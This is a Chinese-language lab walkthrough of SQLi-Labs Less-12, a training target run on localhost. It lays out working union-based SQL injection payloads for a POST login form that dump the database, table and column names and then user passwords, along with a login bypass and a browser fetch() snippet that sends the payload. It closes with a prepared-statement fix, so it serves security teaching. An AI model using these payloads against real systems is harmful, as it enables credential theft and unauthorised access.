# SQLi-Labs Less-12 POST 括号双引号注入 通关笔记

> L12 = L11 的 POST + L4 的括号双引号。
>
> 有回显位，所以还能用 union。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-12 (POST - Error Based - Double quotes - String with twist) |
| 地址 | `http://localhost/sqli-labs/Less-12/` |
| 传参 | POST（`uname` / `passwd`） |
| 类型 | 字符型 + 双引号 + **括号** |
| 回显位 | ✅ 有 |

---

## 二、后台代码

```php
$uname = $_POST['uname'];
$uname = '"'.$uname.'"';                                  // 加双引号
$sql = "SELECT username, password FROM users
        WHERE username=($uname) and password=($passwd) LIMIT 0,1";
```

**等价于：**

```sql
WHERE username=("$uname") and password=("$passwd")
```

**两个特点：**

| 特点 | 说明 |
| --- | --- |
| 双引号包裹 | 闭合要 `"` |
| 外面还有括号 | 闭合还要 `)` |
| **有回显位** | `echo $row['username']` 还在 |

**所以闭合符 = `")`**

---

## 三、我的解题步骤

### 步骤 1：找回显位

```
uname=-1") union select 1,2 -- 
passwd=x
```

实测结果：

```
Your Login name:1
Your Password:2
```

**两列都显示。**

### 步骤 2：爆库名

```
uname=-1") union select database(),version() -- 
passwd=x
```

实测：

```
security | 5.7.26
```

### 步骤 3：爆表名

```
uname=-1") union select 1,group_concat(table_name)
from information_schema.tables where table_schema=database() -- 
passwd=x
```

实测：

```
1 | emails,referers,uagents,users
```

### 步骤 4：爆字段

```
uname=-1") union select 1,group_concat(column_name)
from information_schema.columns
where table_name='users' and table_schema=database() -- 
```

实测：

```
1 | id,username,password
```

### 步骤 5：爆数据

```
uname=-1") union select 1,group_concat(username,0x3a,password) from users -- 
```

实测：

```
1 | Dumb:Dumb,Angelina:I-kill-you,...,admin4:admin4
```

### 步骤 6：万能登录

```
uname=1") or 1=1 -- 
passwd=x
```

实测：

```
Your Login name:Dumb
Your Password:Dumb
```

---

## 四、原理分析

### 4.1 闭合要配对三层

```sql
WHERE username=("1") -- ')...
              └┬┘ └┬┘
            双引号 括号
```

**`"` 关掉字符串，`)` 关掉括号，`--` 注释掉剩下的。**

**少一个都报语法错。**

### 4.2 为什么第一个参数就够了

```sql
WHERE username=("...") and password=("$passwd")
```

**`-- ` 把 `and password=...` 整段注释掉了。**

**所以 `passwd` 填什么都行。**

---

## 五、和 L11 / L4 的关系

| | L11 | L4 | **L12** |
| --- | --- | --- | --- |
| 传参 | POST | GET | **POST** |
| 闭合 | `'` | `")` | **`")`** |
| 回显位 | 有 | 有 | **有** |

**L12 = L4 的闭合 + L11 的传参方式。**

---

## 六、踩坑

### 坑 1：`-- ` 后面的空格

**自己拼 POST body 时用 `-- `（空格结尾），不要用 `--+`（会被编码成 `%2B`）。**

### 坑 2：只写 `"` 不写 `)`

**会报语法错误。因为括号没闭合。**

### 坑 3：以为 POST 要抓包才能做

**浏览器 Console 一行 fetch 就行。**

```js
fetch('/sqli-labs/Less-12/',{method:'POST',
headers:{'Content-Type':'application/x-www-form-urlencoded'},
body:'uname='+encodeURIComponent('-1") union select 1,2 -- ')+'&passwd=x&submit=Submit'})
.then(r=>r.text()).then(t=>document.body.innerHTML=t)
```

---

## 七、防御

```php
$stmt = $mysqli->prepare(
  "SELECT username, password FROM users WHERE username=? AND password=? LIMIT 0,1");
$stmt->bind_param('ss', $uname, $passwd);
$stmt->execute();
```

**预编译一上，所有引号括号都失效。**

---

## 八、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `")` |
| 传参 | POST |
| 回显位 | 有 → union |
| 结果 | 14 条账号密码 |

**一句话**：

> **L12 就是 L4 换成了 POST——闭合 `")`，方法 union。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [OWASP: SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
